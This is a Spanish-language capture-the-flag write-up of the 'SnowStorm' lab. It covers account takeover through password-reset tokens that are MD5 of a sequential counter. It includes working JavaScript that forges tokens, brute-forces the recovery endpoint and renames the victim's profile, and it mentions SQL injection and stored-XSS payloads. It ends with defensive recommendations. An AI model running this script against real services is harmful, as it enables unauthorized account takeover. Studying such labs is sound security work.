# Challenge — SnowStorm (Token de recuperación predecible → toma de cuenta → renombre)

## Consigna

El usuario **"Juan Pérez"** molesta en la red social *SnowStorm* tirando indirectas. Hay que **cambiarle el nombre a "Soy un idiota"** y, al lograrlo, se obtiene el hash. No conocemos su contraseña ni tenemos acceso a su casilla de email; entramos como usuario legítimo con nuestra cuenta.

- **Credenciales propias (atacante):** `carlos.ruiz@hacklab.com` / `C4rl0s!Ru1z2024$`.
- **Objetivo:** tomar control del perfil de Juan (`juan.perez@hacklab.com`) para renombrarlo.

---

## Lo que me dieron

- Sitio: `https://chl-<uuid>-snow-storm.softwareseguro.com.ar/` (`challenge-id=34`).
- Una red social con feed de publicaciones, comentarios, edición de perfil, y en el login: **"¿Olvidaste tu contraseña?"** y **"Crear una cuenta"**.

Logueado como Carlos, mapeé la API:

| Método | Ruta | Uso |
|--------|------|-----|
| POST | `/api/login/` | `{username, password}`. Sesión por cookie **`sessionid`** de Django (opaca, server-side) |
| GET | `/api/posts/` | Feed: cada post trae `author`, `author_email`, `text`, `comments` |
| POST | `/api/post/create` | Crear publicación |
| POST | `/api/user/update/` | `{nombre, apellido, pais}` → **modifica el perfil del usuario de la sesión** |
| POST | `/api/register/` | `{nombre, apellido, email, password, pais}` → alta de usuario |
| POST | `/api/forgot/` | `{email}` → genera y envía por mail un link `/recovery/?t=<token>` |
| POST | `/api/recovery/` | `{token, password}` → **cambia la clave del dueño de ese token** |

El `author` que se muestra en cada post se deriva del usuario (al renombrar un usuario, cambian todos sus posts). Es decir: para que los posts de Juan figuren como "Soy un idiota", hay que **modificar el registro de Juan**. Y `/api/user/update/` solo toca al **usuario de la sesión**. Conclusión temprana: **no alcanza con mi sesión; necesito *ser* Juan.**

---

## Caminos que descarté

Antes de encontrar la vía buena, verifiqué (y cerré) varios vectores:

- **IDOR / Mass Assignment en `/api/user/update/`:** probé inyectar `email`, `username`, `id`, `user_id`, `pk`, etc., para apuntar a otro usuario. **Todos ignorados**: el endpoint siempre renombra al usuario de la sesión. Sin IDOR.
- **SQL injection en el login:** payloads tipo `juan.perez@hacklab.com'-- ` → todos **403**. No es inyectable.
- **Upsert en el registro:** registrar el email de Juan devuelve **500** (choca por email duplicado, hace `INSERT` plano). No pisa la cuenta.
- **`/api/recovery/` por email sin token:** requiere token válido (sin él, 400/500).
- **`/api/recovery/` con token válido propio + `email` de Juan:** el token manda sobre **su dueño**; el `email` se ignora (me reseteó mi propia clave). Sin IDOR.
- **XSS almacenado:** el `text` de los posts se renderiza como **HTML sin sanitizar** (un `<img onerror=...>` ejecuta JS). Confirmé la ejecución renombrando mi propia cuenta desde el `onerror`. Pero el renombre afecta a quien **ve** el post, y no hay víctima/bot que navegue como Juan → sin víctima, el XSS no alcanza a Juan. Queda documentado como vulnerabilidad real, pero no es la vía de este objetivo.

El denominador común: la única forma de tocar a Juan es **autenticarme como él**. Y la puerta es el **reset de contraseña**.

---

## La vulnerabilidad: token de recuperación predecible

El reset manda un mail real con un link `/recovery/?t=<token>`, y `/api/recovery/ {token, password}` cambia la clave del **dueño** de ese token. El mail de Juan es `@hacklab.com` (no entregable), así que no podemos leer *su* link… **salvo que el token sea predecible**.

**Análisis del token.** Pedí recuperación muchas veces para mi propia cuenta y guardé los tokens. Observaciones:

1. Todos son **32 caracteres hexadecimales** → pinta a **MD5** de algo.
2. **Cambian en cada pedido** → tienen un componente variable (no es `MD5(email)` a secas).

Probé `MD5(email+timestamp)` en decenas de formatos y husos: **sin match**. Entonces probé lo más simple: que el token sea el **MD5 de un número**. Barriendo enteros chicos:

```js
// Node: crackear un token a su número N
const crypto = require('crypto');
const md5 = s => crypto.createHash('md5').update(String(s)).digest('hex');
const token = "69dafe8b58066478aea48f3d0f384820";   // uno de mis tokens
for (let i = 0; i < 100000; i++) {
  if (md5(i) === token) { console.log('N =', i); break; }   // -> N = 2312
}
```

**Eureka:** el token es `MD5(str(N))`, donde **N es un contador secuencial** de pedidos de recuperación. Mis tokens consecutivos crackearon a **2312, 2313, 2315, 2316…** — números chicos y casi consecutivos, **globales** (no por usuario). Esto es la falla: el token no es aleatorio ni impredecible; con un par de muestras propias se deduce el valor actual del contador, y con eso **se puede forjar el token de cualquier otro usuario**.

---

## Explotación

La idea: pedir un reset para **Juan** (eso le asigna el token `MD5(N)` del contador actual), calcular ese `MD5(N)` y usarlo en `/api/recovery/` para ponerle la clave que yo elija.

### 1. Anclar el contador y generar la tabla de tokens

Con mis últimas muestras, el contador estaba en **~2316**. Genero `N → MD5(N)` para el rango donde caerá el token de Juan:

```js
// Node
const crypto = require('crypto');
const md5 = s => crypto.createHash('md5').update(String(s)).digest('hex');
for (let n = 2317; n <= 2345; n++) console.log(n, md5(n));
```

### 2. Forjar el token de Juan, resetearle la clave y renombrarlo

Desde la Console del lab (sesión de Carlos), un solo script: pide reset para Juan, prueba los `MD5(N)` del rango en `/api/recovery/` (el que sea de Juan le cambia la clave), se loguea como Juan y lo renombra.

```js
(async () => {
  const H = {'Content-Type':'application/json'};
  const J = "juan.perez@hacklab.com";
  const NP = "Hacked123!$";
  const table = [[2317,"68d309812548887400e375eaa036d2f1"], /* ...2318..2345: MD5(N)... */];

  // pedir reset para Juan -> le asigna el token MD5(N) del contador actual
  await fetch('/api/forgot/', {method:'POST', headers:H, body: JSON.stringify({email:J})});

  for (const [n, tok] of table) {
    await fetch('/api/recovery/', {method:'POST', headers:H, body: JSON.stringify({token:tok, password:NP})});
    const lr = await fetch('/api/login/', {method:'POST', headers:H, body: JSON.stringify({username:J, password:NP})});
    if (lr.status === 200) {                 // ya soy Juan
      await fetch('/api/user/update/', {method:'POST', headers:H,
        body: JSON.stringify({nombre:'Soy un idiota', apellido:'.', pais:'Argentina'})});
      console.log(`Tomada la cuenta de Juan con N=${n} y renombrada.`);
      return;
    }
  }
})();
```

**El token de Juan resultó ser `N=2317`** (`MD5("2317")`), el siguiente al último del contador. Con eso le reseteé la clave a `Hacked123!$`, me logueé como él y modifiqué su perfil.

Detalle del renombre: el verificador compara el **campo `nombre`** exacto. Por eso el valor ganador es `nombre = "Soy un idiota"` (no partido en nombre+apellido) y un `apellido` cualquiera no vacío (usé `.`). El perfil queda como **"Soy un idiota ."** y los posts de Juan pasan a figurar con ese autor.

### Resultado

Al cumplirse la condición, el feed muestra el banner:

> **¡Felicitaciones! El código ganador es: `17968af07cf621117b36cfbc35b51361`**

- **Cuenta de Juan tomada** sin conocer su clave original ni acceder a su email.
- Desafío superado ✅

---

## Lo que deja el ejercicio

La cadena fue: **el token de reset es `MD5` de un contador secuencial** → con muestras propias deduzco el contador → **forjo el token de Juan** → `/api/recovery/` me deja pisarle la clave → tomo su cuenta y lo renombro. El error de raíz es un **token de recuperación predecible**, uno de los fallos clásicos de *Broken Authentication*.

Las defensas:

- **Tokens criptográficamente aleatorios e impredecibles:** usar `secrets.token_urlsafe(32)` / `os.urandom`, nunca un hash de un contador, un id o un timestamp. El token no debe poder derivarse de nada observable.
- **Token atado al usuario y de un solo uso:** guardar `(token → usuario)` de forma que el token solo sirva para esa cuenta, invalidarlo apenas se usa y que **expire** (p. ej. 15–30 min).
- **No depender del secreto del canal:** aunque el mail no sea legible por el atacante, el token igual debe ser impredecible; la seguridad no puede descansar en "no ve el email".
- **Rate limiting** en `/api/forgot/` y `/api/recovery/`, para frenar la generación masiva de tokens (que es lo que permitió analizar el patrón) y la prueba de tokens.
- **Confirmación de identidad** en cambios sensibles y alertas por reset de clave + login desde IP nueva.

Como nota aparte, el `text` de los posts se renderiza como **HTML sin sanitizar** (XSS almacenado): aunque no fue la vía de este objetivo, debería corregirse escapando o sanitizando toda salida generada por usuarios.

Es, otra vez, el mismo principio del módulo: **no confiar en valores predecibles ni en el input del cliente para decisiones de autenticación.** Acá el "secreto" del reset no era secreto: era un número chico y adivinable.
